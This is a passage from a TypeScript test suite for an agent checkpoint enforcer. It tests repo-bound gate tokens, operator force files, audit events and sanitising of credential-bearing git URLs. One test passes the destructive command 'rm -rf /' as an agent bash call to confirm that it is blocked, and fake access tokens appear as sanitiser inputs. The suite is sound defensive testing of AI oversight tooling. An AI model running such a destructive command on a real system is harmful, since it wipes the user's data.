            equal(fired.length, 1, "no mode file: bare-shell argv -p with no PI_MODE is a warn DEFAULT — the note MUST fire exactly once");
            const startup = auditEntries.find((x) => x.event === "startup");
            ok(startup && startup.mode === "warn", "control also resolves warn (via the argv default)");
          },
        );
      });
    });
  } finally { warnCaptureStop(); auditRelease(); }
});

await test("cross-session isolation: A's one-shot advance consumes only the file A's checkpoint consumed (phase/repo binding)", async () => {
  _resetStateForTest();
  const { pi, handlers } = fakePi();
  auditCapture();
  try {
    _setRepoForTest("test-repo");
    // session A advances via a force file for ITS phase
    writeForceFile(FORCE_GOOD);
    await withEnv(GATE_ENV, async () => {
      sequenceEnforcer(pi as any);
      _pushSkillForTest("/repo/skills/check/SKILL.md", checkpointSkillSteps(), 0);
      await handlers.tool_call!({ toolName: "read", toolCallId: "a1", input: { path: "x" } });
      equal(_stackForTest()[0]!.stepIndex, 1, "A advanced");
      ok(!existsSync(forceFilePath()), "force file consumed by A's advance");
      // ONE-SHOT: one file per checkpoint — A's advance consumed the plan file; a
      // SECOND checkpoint needs a FRESH file (the operator writes one per step).
      writeForceFile({ ...FORCE_GOOD, phase: "implement" });
      const r = checkpointTokenOk(makeStep({ gate: "checkpoint", token_phase: "implement" }));
      ok(r.ok, "a fresh right-phase force passes the next checkpoint (operator writes one per checkpoint)");
      ok(existsSync(forceFilePath()), "second file untouched until ITS checkpoint advances (one-shot per checkpoint)");
    });
  } finally { auditRelease(); _setForceFileForTest(null); _setRepoForTest(null); }
});

await test("real-token-wins advance consumes a present force file (one-shot invariant across token paths)", async () => {
  _resetStateForTest();
  const { pi, handlers } = fakePi();
  auditCapture();
  try {
    _setRepoForTest("test-repo");
    await withEnv(GATE_ENV, async () => {
      sequenceEnforcer(pi as any);
      _pushSkillForTest("/repo/skills/check/SKILL.md", checkpointSkillSteps(), 0);
      writeForceFile(FORCE_GOOD);
      writeToken(new Date().toISOString(), { phase: "plan", repo: "test-repo" }); // REAL token ALSO fresh AND repo-bound
      await handlers.tool_call!({ toolName: "read", toolCallId: "rw1", input: { path: "x" } });
      equal(_stackForTest()[0]!.stepIndex, 1, "advanced via the real token");
      ok(!existsSync(forceFilePath()), "force file consumed despite the real-token advance (must never pass a same-phase adjacent checkpoint)");
      const pass = auditEntries.filter((x) => x.event === "checkpoint_force_pass");
      // #383 (Task 3) FLIP: the REAL token drove the advance — the force file
      // was consumed (one-shot invariant) but never HONORED, so no force_pass
      // audit (the viaForce criterion: emit ONLY when the file actually passed).
      equal(pass.length, 0, "real-token-wins consume emits NO checkpoint_force_pass (was: audited — flipped)");
    });
  } finally { auditRelease(); _setForceFileForTest(null); _setTokenFileForTest(null); _setRepoForTest(null); }
});

await test("mismatched-phase force file is LEFT for its own checkpoint (phase-aware consumption)", async () => {
  _resetStateForTest();
  const { pi, handlers } = fakePi();
  auditCapture();
  try {
    _setRepoForTest("test-repo");
    await withEnv(GATE_ENV, async () => {
      sequenceEnforcer(pi as any);
      _pushSkillForTest("/repo/skills/check/SKILL.md", checkpointSkillSteps(), 0); // plan checkpoint
      writeForceFile({ ...FORCE_GOOD, phase: "implement" }); // operator pre-wrote the IMPLEMENT file
      writeToken(new Date().toISOString(), { phase: "plan", repo: "test-repo" }); // real plan token advances check1
      await handlers.tool_call!({ toolName: "read", toolCallId: "mm1", input: { path: "x" } });
      equal(_stackForTest()[0]!.stepIndex, 1, "advanced via the real plan token");
      ok(existsSync(forceFilePath()), "implement-phase file survives the plan advance — it is for ITS checkpoint");
      ok(!auditEntries.some((x) => x.event === "checkpoint_force_pass"), "no false force-pass claim at the wrong step");
    });
  } finally { auditRelease(); _setForceFileForTest(null); _setTokenFileForTest(null); _setRepoForTest(null); }
});

await test("non-passable force file (expired / wrong-repo / future-ts) survives a real-token advance; malformed is cleaned without a force_pass audit", async () => {
  const variants: Array<{ label: string; obj: unknown }> = [
    { label: "expired", obj: { ...FORCE_GOOD, ts: new Date(Date.now() - 61 * 60 * 1000).toISOString() } },
    { label: "wrong-repo", obj: { ...FORCE_GOOD, repo: "other-repo" } },
    { label: "future-ts", obj: { ...FORCE_GOOD, ts: new Date(Date.now() + 5 * 60 * 1000).toISOString() } },
  ];
  for (const v of variants) {
    _resetStateForTest();
    const { pi, handlers } = fakePi();
    auditCapture();
    try {
      _setRepoForTest("test-repo");
      await withEnv(GATE_ENV, async () => {
        sequenceEnforcer(pi as any);
        _pushSkillForTest("/repo/skills/check/SKILL.md", checkpointSkillSteps(), 0);
        writeForceFile(v.obj);
        writeToken(new Date().toISOString(), { phase: "plan", repo: "test-repo" }); // REAL token drives the advance
        await handlers.tool_call!({ toolName: "read", toolCallId: "fv1", input: { path: "x" } });
        equal(_stackForTest()[0]!.stepIndex, 1, `${v.label}: advanced via the real token`);
        ok(existsSync(forceFilePath()), `${v.label}: non-passable force file survives the advance (never consumed — it could not pass this checkpoint)`);
        ok(!auditEntries.some((x) => x.event === "checkpoint_force_pass"), `${v.label}: no false force-pass audit`);
      });
    } finally { auditRelease(); _setForceFileForTest(null); _setTokenFileForTest(null); _setRepoForTest(null); }
  }
  // malformed: cleaned up on the advance, but WITHOUT a force_pass audit (it never passed anything)
  _resetStateForTest();
  const { pi, handlers } = fakePi();
  auditCapture();
  try {
    _setRepoForTest("test-repo");
    await withEnv(GATE_ENV, async () => {
      sequenceEnforcer(pi as any);
      _pushSkillForTest("/repo/skills/check/SKILL.md", checkpointSkillSteps(), 0);
      writeForceFile("{not json");
      writeToken(new Date().toISOString(), { phase: "plan", repo: "test-repo" });
      await handlers.tool_call!({ toolName: "read", toolCallId: "fv2", input: { path: "x" } });
      equal(_stackForTest()[0]!.stepIndex, 1, "malformed: advanced via the real token");
      ok(!existsSync(forceFilePath()), "malformed: file cleaned up on the advance (never passable — no trap left)");
      ok(!auditEntries.some((x) => x.event === "checkpoint_force_pass"), "malformed: no force-pass audit (it never passed anything)");
    });
  } finally { auditRelease(); _setForceFileForTest(null); _setTokenFileForTest(null); _setRepoForTest(null); }
});


// ── #383 Task 3: enforcer repo binding + no-board-skip audit (T1–T16) ──
section("T-series — #383 Task 3: repo binding + no-board-skip audit");

// The frozen old-contract proxy (T10a): a minimal reader that consumes ONLY
// phase/verdict/ts — the additive-contract regression net. New token fields
// (mode, repo, unknown extras) must never break a reader that predates them.
function minimalOldContractReader(tokenPath: string, requiredPhase: string): { ok: boolean } {
  let t: any;
  try { t = JSON.parse(readFileSync(tokenPath, "utf-8")); } catch { return { ok: false }; }
  if (t.verdict !== "CLEAR") return { ok: false };
  const ts = parseTokenTs(t.ts);
  if (ts === null || Date.now() - ts > 600_000 || ts > Date.now()) return { ok: false };
  if (t.phase !== requiredPhase) return { ok: false };
  return { ok: true };
}

// The checker's `_is_no_board` signal set (B23's 14 names — shared constants).
// T11 execs the REAL vendored checker with these cleared so the exec env is a
// genuine no-board tenant.
const NOBOARD_SIGNAL_NAMES = [
  "PARALLEL_CHECK_SB_URL", "SUPABASE_URL_ORG_DATA", "SUPABASE_URL",
  "PARALLEL_CHECK_SB_KEY", "SUPABASE_SERVICE_ROLE_KEY_ORG_DATA", "SUPABASE_SERVICE_ROLE_KEY",
  "SUPABASE_ANON_KEY_ORG_DATA", "SUPABASE_ANON_KEY",
  "SWARM_CARD_ID", "CARD_ID", "AGENT_ID", "SWARM_AGENT_ID",
  "SWARM_TOUCHED_PATHS", "TOUCHED_PATHS",
];

// A real-ish consumer git repo for T11's joint checker→enforcer test: bare
// origin + seeded main (backdated commit so the guard's foreign-activity
// recency check passes deterministically).
function makeNoBoardRepo(dir: string): { seed: string; originUrl: string } {
  const common = join(dir, "bare.git");
  execSync(`git init --bare -q -b main "${common}"`);
  const seed = join(dir, "seed");
  execSync(`git clone -q "${common}" "${seed}"`);
  execSync(`git -C "${seed}" config user.email noboard@test.local`);
  execSync(`git -C "${seed}" config user.name noboard`);
  writeFileSync(join(seed, "f.txt"), "x\n");
  execSync(`git -C "${seed}" add -A`);
  execSync(`git -C "${seed}" commit -q -m seed`, {
    env: { ...process.env, GIT_AUTHOR_DATE: "2020-01-01T00:00:00Z", GIT_COMMITTER_DATE: "2020-01-01T00:00:00Z" },
  });
  execSync(`git -C "${seed}" push -q origin main`);
  const originUrl = execSync(`git -C "${seed}" remote get-url origin`, { encoding: "utf-8" }).trim();
  return { seed, originUrl };
}

// ── #383 (Task 3) P2-1/P3-1: sanitizeRemoteUrl — Python urlsplit parity battery ──
// Mirrors test_b26_credential_userinfo_sanitized in
// scripts/test_parallel_work_check.py (urlsplit: ANY userinfo stripped via
// rsplit("@",1); scp-form/plain https byte-identical; unbalanced-bracket
// netloc → urlsplit ValueError → "unknown"; scheme LOWERCASED on rebuild).
section("sanitizeRemoteUrl — Python urlsplit parity (P2-1/P3-1)");

await test("P2-1: uppercase-scheme credential URL → scheme LOWERCASED + userinfo stripped (urlsplit parity)", () => {
  equal(sanitizeRemoteUrl("HTTPS://TOKEN@github.com/org/repo.git"), "https://github.com/org/repo.git");
});

await test("P2-1: bare-PAT userinfo (no colon — the P2 gap) → stripped", () => {
  equal(sanitizeRemoteUrl("https://ghp_FAKETOKEN@github.com/daniel-ospina/consumer.git"), "https://github.com/daniel-ospina/consumer.git");
});

await test("P2-1: user:pass@ userinfo → stripped, URL form preserved", () => {
  equal(sanitizeRemoteUrl("https://x-access-token:ghp_FAKETOKEN@github.com/daniel-ospina/consumer.git"), "https://github.com/daniel-ospina/consumer.git");
});

await test("P2-1: ssh://git@ → userinfo stripped to host:port", () => {
  equal(sanitizeRemoteUrl("ssh://git@github.com/daniel-ospina/consumer.git"), "ssh://github.com/daniel-ospina/consumer.git");
});

await test("P2-1: scp-form (no scheme) → byte-identical (the normal ssh remote)", () => {
  equal(sanitizeRemoteUrl("git@github.com:daniel-ospina/consumer.git"), "git@github.com:daniel-ospina/consumer.git");
});

await test("P2-1: plain https (no userinfo) → untouched (case preserved like Python's raw return)", () => {
  equal(sanitizeRemoteUrl("https://github.com/daniel-ospina/consumer.git"), "https://github.com/daniel-ospina/consumer.git");
});

await test("P2-1: IPv6 + port preserved through the userinfo strip", () => {
  equal(sanitizeRemoteUrl("https://user@[::1]:8443/org/repo.git"), "https://[::1]:8443/org/repo.git");
});

await test("P3-1: unbalanced-bracket netloc → 'unknown' (urlsplit ValueError parity), with and without userinfo", () => {
  equal(sanitizeRemoteUrl("https://user@[::1/org/repo.git"), "unknown");
  equal(sanitizeRemoteUrl("https://[::1/org/repo.git"), "unknown");
  equal(sanitizeRemoteUrl("https://user@host]/org/repo.git"), "unknown");
});

await test("P3-1 (FINAL senior): balanced-but-invalid bracketed host → 'unknown' (Python 3.12 urlsplit ValueError parity)", () => {
  // https://[notanip]/org/repo.git → Python ValueError ("does not appear to be
  // an IPv4 or IPv6 address") → checker writes "unknown"; the old XOR check
  // passed the mangled netloc through verbatim → spurious cross-repo BLOCK.
  equal(sanitizeRemoteUrl("https://[notanip]/org/repo.git"), "unknown");
  // bracketed IPv4 → Python "An IPv4 address cannot be in brackets" → unknown
  equal(sanitizeRemoteUrl("https://[127.0.0.1]:8080/org/repo.git"), "unknown");
  // bare hex (no colon) / empty brackets → Python ipaddress ValueError → unknown
  equal(sanitizeRemoteUrl("https://[deadbeef]/org/repo.git"), "unknown");
  equal(sanitizeRemoteUrl("https://[]/org/repo.git"), "unknown");
  // real IPv6 forms stay PRESERVED (the battery's https://[::1]:8080 case
  // stays — kept above at P2-1 — and the IPv4-mapped form too)
  equal(sanitizeRemoteUrl("https://[2001:db8::1]/org/repo.git"), "https://[2001:db8::1]/org/repo.git");
  equal(sanitizeRemoteUrl("https://[::ffff:192.0.2.1]/org/repo.git"), "https://[::ffff:192.0.2.1]/org/repo.git");
  equal(sanitizeRemoteUrl("https://[ABCD::EF01]/org/repo.git"), "https://[ABCD::EF01]/org/repo.git");
});

await test("P3-1 (FINAL mechanical): loose-regex survivors Python urlsplit rejects → 'unknown' (net.isIP === 6 mirror)", () => {
  // The old character-class regex (/^[0-9a-fA-F:.]+$/ + ≥1 colon) PRESERVED
  // all of these; Python 3.12 urlsplit raises ValueError (checker writes
  // "unknown") while the enforcer bound the raw URL → spurious cross-repo
  // BLOCK. Node net.isIP returns 0 for every shape → "unknown", matching.
  equal(sanitizeRemoteUrl("https://[:1]/o.git"), "unknown");
  equal(sanitizeRemoteUrl("https://[1:2]/o.git"), "unknown");
  equal(sanitizeRemoteUrl("https://[::::]/o.git"), "unknown");
  equal(sanitizeRemoteUrl("https://[1:2:3:4:5:6:7:8:9]/o.git"), "unknown");
  equal(sanitizeRemoteUrl("https://[12345::1]/o.git"), "unknown");
  equal(sanitizeRemoteUrl("https://[a:b]/o.git"), "unknown");
});

await test("P3-1 (FINAL mechanical): zone-ID bracketed host → PRESERVED (Node ≥22 isIP accepts zone-IDs, matching Python 3.12)", () => {
  // Verified parity on the pi runtime: Python 3.12.13 urlsplit preserves
  // [fe80::1%eth0] AND Node v22.23.2 net.isIP("fe80::1%eth0") === 6 — the
  // isIP mirror is COMPLETE here (the pre-22 Node behavior — isIP 0 for
  // zone-IDs — would fail CLOSED to "unknown", a spurious BLOCK, never a
  // silent pass). This test pins the v22 behavior so a Node downgrade is
  // caught by the suite instead of silently diverging.
  equal(sanitizeRemoteUrl("https://[fe80::1%eth0]/o.git"), "https://[fe80::1%eth0]/o.git");
});

// T1 — core binding matrix: match / mismatch / both-unknown / unknown-vs-remote
await test("T1: token repo match → ok; mismatch → named BLOCK (gate binding)", () => {
  try {
    _setRepoForTest(TEST_REPO);
    writeToken(new Date().toISOString(), { phase: "plan", repo: TEST_REPO });
    ok(checkpointTokenOk(checkpointStep(), { enforceBinding: true }).ok, "matching repo binds");
    _setTokenFileForTest(null);
    writeToken(new Date().toISOString(), { phase: "plan", repo: OTHER_REPO });
    const bad = checkpointTokenOk(checkpointStep(), { enforceBinding: true });
    ok(!bad.ok, "repo mismatch BLOCKs");
    ok(bad.reason.includes("repo") && bad.reason.includes("does not match"), "named-reason repo mismatch");
  } finally { _setTokenFileForTest(null); _setRepoForTest(null); }
});

await test("T1: both-'unknown' → pass (no-remote parity); unknown-vs-remote → BLOCK", () => {
  try {
    _setRepoForTest("unknown");
    writeToken(new Date().toISOString(), { phase: "plan", repo: "unknown" });
    ok(checkpointTokenOk(checkpointStep(), { enforceBinding: true }).ok, "both-unknown binds (no-remote parity)");
    _setTokenFileForTest(null);
    writeToken(new Date().toISOString(), { phase: "plan", repo: TEST_REPO });
    ok(!checkpointTokenOk(checkpointStep(), { enforceBinding: true }).ok, "token remote vs binding unknown → BLOCK");
  } finally { _setTokenFileForTest(null); _setRepoForTest(null); }
});

await test("T1: binding-free without opts — direct-call default unchanged (existing callers)", () => {
  try {
    writeToken(new Date().toISOString(), { phase: "plan" });
    ok(checkpointTokenOk(checkpointStep()).ok, "no opts → binding-free");
  } finally { _setTokenFileForTest(null); }
});

await test("T1: legacy repo-less token under enforced binding → named BLOCK (deploy-window reverse edge)", () => {
  try {
    _setRepoForTest(TEST_REPO);
    writeToken(new Date().toISOString(), { phase: "plan", repo: undefined as any }); // no repo field (pre-#383 reader)
    const r = checkpointTokenOk(checkpointStep(), { enforceBinding: true });
    ok(!r.ok, "repo-less legacy token BLOCKs under binding");
    ok(r.reason.includes("repo"), "named repo reason — remedy: re-run the checker once");
  } finally { _setTokenFileForTest(null); _setRepoForTest(null); }
});

await test("T1: legacy fixture — pre-#383 abspath-form repo (repo_path) BLOCKs vs URL-form binding", () => {
  try {
    _setRepoForTest(TEST_REPO);
    writeToken(new Date().toISOString(), { phase: "plan", repo: "/Users/danielospina/swarm" }); // old _apply_token wrote the abspath
    const r = checkpointTokenOk(checkpointStep(), { enforceBinding: true });
    ok(!r.ok, "abspath-form token BLOCKs vs URL-form binding");
    ok(r.reason.includes("repo"), "named repo reason");
  } finally { _setTokenFileForTest(null); _setRepoForTest(null); }
});

await test("T1: mode tolerance — a mode:'no-board-skip' token binds like a board token; mode surfaced on the result", () => {
  try {
    _setRepoForTest(TEST_REPO);
    writeToken(new Date().toISOString(), { phase: "plan", repo: TEST_REPO, mode: "no-board-skip" });
    const r = checkpointTokenOk(checkpointStep(), { enforceBinding: true });
    ok(r.ok, "skip-mode token binds");
    equal(r.mode, "no-board-skip", "token mode surfaced on the result");
  } finally { _setTokenFileForTest(null); _setRepoForTest(null); }
});

await test("P3-3 (FINAL senior): binding-fail reason echoes the SANITIZED token repo (no credential leak; repo still named)", () => {
  try {
    _setRepoForTest(OTHER_REPO);
    // tampered credential-bearing token (the checker sanitizes token.repo, so
    // this needs a tampered token — ~nil exposure, but the reason must not
    // interpolate raw credentials; the skip-audit's repo is already sanitized)
    writeToken(new Date().toISOString(), { phase: "plan", repo: "https://user:pass@github.com/org/repo.git" });
    const r = checkpointTokenOk(checkpointStep(), { enforceBinding: true });
    ok(!r.ok, "divergent credential-bearing token BLOCKs (host differs from the binding)");
    ok(r.reason.includes('token repo "https://github.com/org/repo.git"'), "reason names the SANITIZED repo (userinfo stripped, host survives)");
    ok(!r.reason.includes("user:pass"), "credentials never leak into the reason / console output");
    ok(r.reason.includes("does not match"), "named-repo mismatch retained");
  } finally { _setTokenFileForTest(null); _setRepoForTest(null); }
});

// T2 — skip audit at the real-token advance site (T6(d) field contract merged)
await test("T2: skip-mode token advance (real-token site) → exactly ONE checkpoint_no_board_skip with mode-domain fields", async () => {
  _resetStateForTest();
  const { pi, handlers } = fakePi();
  auditCapture();
  try {
    _setRepoForTest(TEST_REPO);
    await withEnv(GATE_ENV, async () => {
      sequenceEnforcer(pi as any);
      _pushSkillForTest("/repo/skills/t2/SKILL.md", checkpointSkillSteps(), 0);
      writeToken(new Date().toISOString(), { phase: "plan", repo: TEST_REPO, mode: "no-board-skip" });
      await handlers.tool_call!({ toolName: "read", toolCallId: "t2", input: { path: "x" } });
      equal(_stackForTest()[0]!.stepIndex, 1, "advanced");
      const skip = auditEntries.filter((x) => x.event === "checkpoint_no_board_skip");
      equal(skip.length, 1, "exactly ONE skip audit");
      const e = skip[0]!;
      equal(e.token_mode, "no-board-skip", "token_mode field (mode domain — distinct from enforcer mode)");
      equal(e.mode, "gate", "enforcer mode field");
      equal(e.phase, "plan", "phase field (Task 4 tripwire data contract)");
      equal(e.repo, TEST_REPO, "repo field (Task 4 tripwire data contract)");
      equal(e.step, "check", "step named");
    });
  } finally { auditRelease(); _setTokenFileForTest(null); _setRepoForTest(null); }
});

// T3 — skip audit at the tool_result-marker advance (T6(e))
await test("T3: skip audit fires on the tool_result-marker advance (canonical no-board flow)", async () => {
  _resetStateForTest();
  const { pi, handlers } = fakePi();
  auditCapture();
  try {
    _setRepoForTest(TEST_REPO);
    await withEnv(GATE_ENV, async () => {
      sequenceEnforcer(pi as any);
      _pushSkillForTest("/repo/skills/t3/SKILL.md", checkpointSkillSteps(), 0);
      const res = await handlers.tool_call!({ toolName: "bash", toolCallId: "t3", input: { command: "parallel_work_check.sh plan" } });
      ok(!res || !res.block, "escape allowed");
      equal(_stackForTest()[0]!.stepIndex, 0, "no advance at tool_call (pending)");
      writeToken(new Date().toISOString(), { phase: "plan", repo: TEST_REPO, mode: "no-board-skip" }); // checker produced the token
      await handlers.tool_result!({ toolName: "bash", toolCallId: "t3" });
      equal(_stackForTest()[0]!.stepIndex, 1, "marker advanced");
      const skip = auditEntries.filter((x) => x.event === "checkpoint_no_board_skip");
      equal(skip.length, 1, "skip audit on the marker advance");
      equal(skip[0]!.token_mode, "no-board-skip", "token_mode field");
      equal(skip[0]!.phase, "plan", "phase field");
    });
  } finally { auditRelease(); _setTokenFileForTest(null); _setRepoForTest(null); }
});

// T4 — negative audits: (a) mode:"" CLEAR → NO skip audit; (b) skip-mode repo mismatch → BLOCK + NO skip audit
await test("T4: mode:'' CLEAR advance → NO skip audit; skip-mode repo-mismatch → BLOCK + NO skip audit", async () => {
  _resetStateForTest();
  const { pi, handlers } = fakePi();
  auditCapture();
  try {
    _setRepoForTest(TEST_REPO);
    await withEnv(GATE_ENV, async () => {
      sequenceEnforcer(pi as any);
      _pushSkillForTest("/repo/skills/t4a/SKILL.md", checkpointSkillSteps(), 0);
      writeToken(new Date().toISOString(), { phase: "plan", repo: TEST_REPO, mode: "" });
      await handlers.tool_call!({ toolName: "read", toolCallId: "t4a", input: { path: "x" } });
      equal(_stackForTest()[0]!.stepIndex, 1, "board-mode token advances");
      ok(!auditEntries.some((x) => x.event === "checkpoint_no_board_skip"), "NO skip audit for a mode:'' token");
    });
  } finally { auditRelease(); _setTokenFileForTest(null); _setRepoForTest(null); }
  _resetStateForTest();
  const { pi: pi4b, handlers: handlers4b } = fakePi();
  auditCapture();
  try {
    _setRepoForTest(TEST_REPO);
    await withEnv(GATE_ENV, async () => {
      sequenceEnforcer(pi4b as any);
      _pushSkillForTest("/repo/skills/t4b/SKILL.md", checkpointSkillSteps(), 0);
      writeToken(new Date().toISOString(), { phase: "plan", repo: OTHER_REPO, mode: "no-board-skip" });
      const res = await handlers4b.tool_call!({ toolName: "bash", toolCallId: "t4b", input: { command: "rm -rf /" } });
      ok(res && res.block, "mismatched-repo skip token BLOCKs");
      ok((res.reason as string).includes("repo"), "named repo reason");
      equal(_stackForTest()[0]!.stepIndex, 0, "no advance");
      ok(!auditEntries.some((x) => x.event === "checkpoint_no_board_skip"), "no skip audit on the blocked call");
    });
  } finally { auditRelease(); _setTokenFileForTest(null); _setRepoForTest(null); }
});

// T5 — the viaForce criterion: force-driven advance with a stale no-board token →
// force_pass audited, NO skip audit (T6(h)); marker advance with a present force
// file (real token wins) → consumed, NO force_pass (T6(g)).
await test("T5: VIAFORCE-driven advance (real token FAILS) with a stale no-board token → force_pass audited, NO skip audit", async () => {
  _resetStateForTest();
  const { pi, handlers } = fakePi();
  auditCapture();
  try {
    _setRepoForTest("test-repo");
    await withEnv(GATE_ENV, async () => {
      sequenceEnforcer(pi as any);
      _pushSkillForTest("/repo/skills/t5/SKILL.md", checkpointSkillSteps(), 0);
      writeForceFile(FORCE_GOOD); // repo test-repo, phase plan, fresh
      writeToken(new Date(Date.now() - 11 * 60 * 1000).toISOString(), { phase: "plan", repo: "test-repo", mode: "no-board-skip" }); // STALE skip token
      await handlers.tool_call!({ toolName: "read", toolCallId: "t5", input: { path: "x" } });
      equal(_stackForTest()[0]!.stepIndex, 1, "advanced via the force file");
      const pass = auditEntries.filter((x) => x.event === "checkpoint_force_pass");
      equal(pass.length, 1, "checkpoint_force_pass audited — the force file DROVE the pass");
      ok(!auditEntries.some((x) => x.event === "checkpoint_no_board_skip"), "no spurious skip audit on a force-driven advance");
    });
  } finally { auditRelease(); _setForceFileForTest(null); _setTokenFileForTest(null); _setRepoForTest(null); }
});

await test("T5: marker advance with a present force file (real token wins) → consumed, NO checkpoint_force_pass", async () => {
  _resetStateForTest();
  const { pi, handlers } = fakePi();
  auditCapture();
  try {
    _setRepoForTest("test-repo");
    await withEnv(GATE_ENV, async () => {
      sequenceEnforcer(pi as any);
      _pushSkillForTest("/repo/skills/t5m/SKILL.md", checkpointSkillSteps(), 0);
      // force file appears AFTER the escape call (at call time the checkpoint is
      // pending — otherwise the tool_call branch would force-advance and the
      // marker would never fire); at result time the REAL token wins.
      const res = await handlers.tool_call!({ toolName: "bash", toolCallId: "t5m", input: { command: "parallel_work_check.sh plan" } });
      ok(!res || !res.block, "escape allowed");
      writeForceFile(FORCE_GOOD);
      writeToken(new Date().toISOString(), { phase: "plan", repo: "test-repo" }); // REAL token appears
      await handlers.tool_result!({ toolName: "bash", toolCallId: "t5m" });
      equal(_stackForTest()[0]!.stepIndex, 1, "marker advanced via the real token");
      ok(!existsSync(forceFilePath()), "force file consumed on the marker advance (one-shot)");
      ok(!auditEntries.some((x) => x.event === "checkpoint_force_pass"), "no force_pass — the real token drove the advance");
    });
  } finally { auditRelease(); _setForceFileForTest(null); _setTokenFileForTest(null); _setRepoForTest(null); }
});

// T6 — emission count (T6(f)): exactly ONE skip audit per advance; guidance
// renders and blocked calls emit none (the audit lives ONLY at the two
// token-driven advance branches, never inside checkpointTokenOk).
await test("T6: exactly ONE skip audit per advance — none on blocked calls or guidance renders", async () => {
  _resetStateForTest();
  const { pi, handlers } = fakePi();
  auditCapture();
  try {
    _setRepoForTest(TEST_REPO);
    await withEnv(GATE_ENV, async () => {
      sequenceEnforcer(pi as any);
      _pushSkillForTest("/repo/skills/t6/SKILL.md", checkpointSkillSteps(), 0);
      writeToken(new Date().toISOString(), { phase: "plan", repo: TEST_REPO, mode: "no-board-skip" });
      const res = await handlers.tool_call!({ toolName: "bash", toolCallId: "t6a", input: { command: "parallel_work_check.sh plan" } });
      ok(res && res.block, "checker re-run blocked at ok-checkpoint");
      equal(_stackForTest()[0]!.stepIndex, 1, "advance still happened (blocked-call rule)");
      let skip = auditEntries.filter((x) => x.event === "checkpoint_no_board_skip");
      equal(skip.length, 1, "exactly ONE skip audit for the advance");
      // guidance renders (State-2 fresh-token and State-1 pending) must not emit
      gateGuidance(checkpointStep());
      gateGuidance(makeStep({ gate: "checkpoint", token_phase: "plan" }), "gate");
      equal(auditEntries.filter((x) => x.event === "checkpoint_no_board_skip").length, 1, "guidance renders emit no skip audit");
    });
  } finally { auditRelease(); _setTokenFileForTest(null); _setRepoForTest(null); }
});

// T7 — audit-sink WRITE failure (T6(i)): no throw escapes to the fail-open
// catch, the advance outcome is unchanged, the failure is surfaced (console.warn).
await test("T7: audit-sink WRITE failure at EACH token-driven advance → no throw, advance unchanged, failure surfaced", async () => {
  for (const label of ["real-token", "marker"]) {
    _resetStateForTest();
    const { pi, handlers } = fakePi();
    warnCaptureStart();
    try {
      _setAuditSinkForTest(() => { throw new Error("simulated sink write failure"); });
      _setRepoForTest(TEST_REPO);
      await withEnv(GATE_ENV, async () => {
        sequenceEnforcer(pi as any);
        _pushSkillForTest("/repo/skills/t7/SKILL.md", checkpointSkillSteps(), 0);
        if (label === "real-token") {
          writeToken(new Date().toISOString(), { phase: "plan", repo: TEST_REPO, mode: "no-board-skip" });
          await handlers.tool_call!({ toolName: "read", toolCallId: "t7a", input: { path: "x" } });
          equal(_stackForTest()[0]!.stepIndex, 1, "advance unchanged despite the sink failure");
        } else {
          const res = await handlers.tool_call!({ toolName: "bash", toolCallId: "t7b", input: { command: "parallel_work_check.sh plan" } });
          ok(!res || !res.block, "escape allowed");
          writeToken(new Date().toISOString(), { phase: "plan", repo: TEST_REPO, mode: "no-board-skip" });
          await handlers.tool_result!({ toolName: "bash", toolCallId: "t7b" });
          equal(_stackForTest()[0]!.stepIndex, 1, "marker advance unchanged despite the sink failure");
        }
      });
    } finally {
      warnCaptureStop();
      _setAuditSinkForTest(null);
      _setTokenFileForTest(null);
      _setRepoForTest(null);
    }
    ok(warns.some((w) => w.includes("audit") && w.includes("failed")), `${label}: sink failure surfaced via console.warn (never silent)`);
    warns = [];
  }
});

await test("T7-ext: auditLog is throw-proof — a THROWING console.warn inside the sink-failure catch does NOT escape into the fail-open catch", async () => {
  _resetStateForTest();
  const { pi, handlers } = fakePi();
  const origWarn = console.warn;
  try {
    // sink failure AND a broken console.warn — the P3-2 hazard: without the
    // defensive try/catch, the warn throw would escape auditLog → land in the
    // handler's fail-open catch → a second broken warn → propagate OUT of the
    // handler (the tool chain would see an error where a plain block was due).
    _setAuditSinkForTest(() => { throw new Error("simulated sink write failure"); });
    console.warn = () => { throw new Error("console.warn itself broken"); };
    _setRepoForTest(TEST_REPO);
    await withEnv(GATE_ENV, async () => {
      sequenceEnforcer(pi as any);
      _pushSkillForTest("/repo/skills/t7x/SKILL.md", checkpointSkillSteps(), 0);
      writeToken(new Date().toISOString(), { phase: "plan", repo: TEST_REPO, mode: "no-board-skip" });
      const res = await handlers.tool_call!({ toolName: "read", toolCallId: "t7x", input: { path: "x" } });
      ok(!res || !res.block, "advancing call not blocked");
      equal(_stackForTest()[0]!.stepIndex, 1, "advance unchanged — auditLog's warn throw did NOT escape");
    });
  } finally {
    console.warn = origWarn;
    _setAuditSinkForTest(null);
    _setTokenFileForTest(null);
    _setRepoForTest(null);
  }
});

// T8 — same-repo DIFFERENT URL format → named BLOCK (Task 4's doc must match:
// same-repo-different-format fails too — re-run from the same checkout form).
await test("T8: same-repo DIFFERENT URL format → named-reason BLOCK (https vs scp of the same bare origin)", () => {
  const d = tmpDir("t8");
  const bare = join(d, "bare.git");
  execSync(`git init --bare -q -b main "${bare}"`);
  const seed = join(d, "seed");
  execSync(`git clone -q "${bare}" "${seed}"`);
  execSync(`git -C "${seed}" config user.email t8@test.local`);
  execSync(`git -C "${seed}" config user.name t8`);
  writeFileSync(join(seed, "f.txt"), "x\n");
  execSync(`git -C "${seed}" add -A`);
  execSync(`git -C "${seed}" commit -q -m seed`);
  execSync(`git -C "${seed}" push -q origin main`);
  const c1 = join(d, "c1"); const c2 = join(d, "c2");
  execSync(`git clone -q "${bare}" "${c1}"`);
  execSync(`git clone -q "${bare}" "${c2}"`);
  const httpsUrl = "https://example.com/org/repo.git";
  const scpUrl = "git@example.com:org/repo.git";
  execSync(`git -C "${c1}" remote set-url origin "${httpsUrl}"`);
  execSync(`git -C "${c2}" remote set-url origin "${scpUrl}"`);
  _setRepoForTest(execSync(`git -C "${c1}" remote get-url origin`, { encoding: "utf-8" }).trim());
  try {
    // a token written from c2 (scp form) — the SAME repo, different URL format
    writeToken(new Date().toISOString(), { phase: "plan", repo: scpUrl });
    const r = checkpointTokenOk(checkpointStep(), { enforceBinding: true });
    ok(!r.ok, "same-repo different URL format → named-reason BLOCK");
    ok(r.reason.includes("repo"), "named repo reason");
  } finally { _setTokenFileForTest(null); _setRepoForTest(null); }
});

// T9 — State-1 guidance at a binding-fail start-phase step: ENFORCE prefix +
// resolved absolute path (the escape-regex-safe print form).
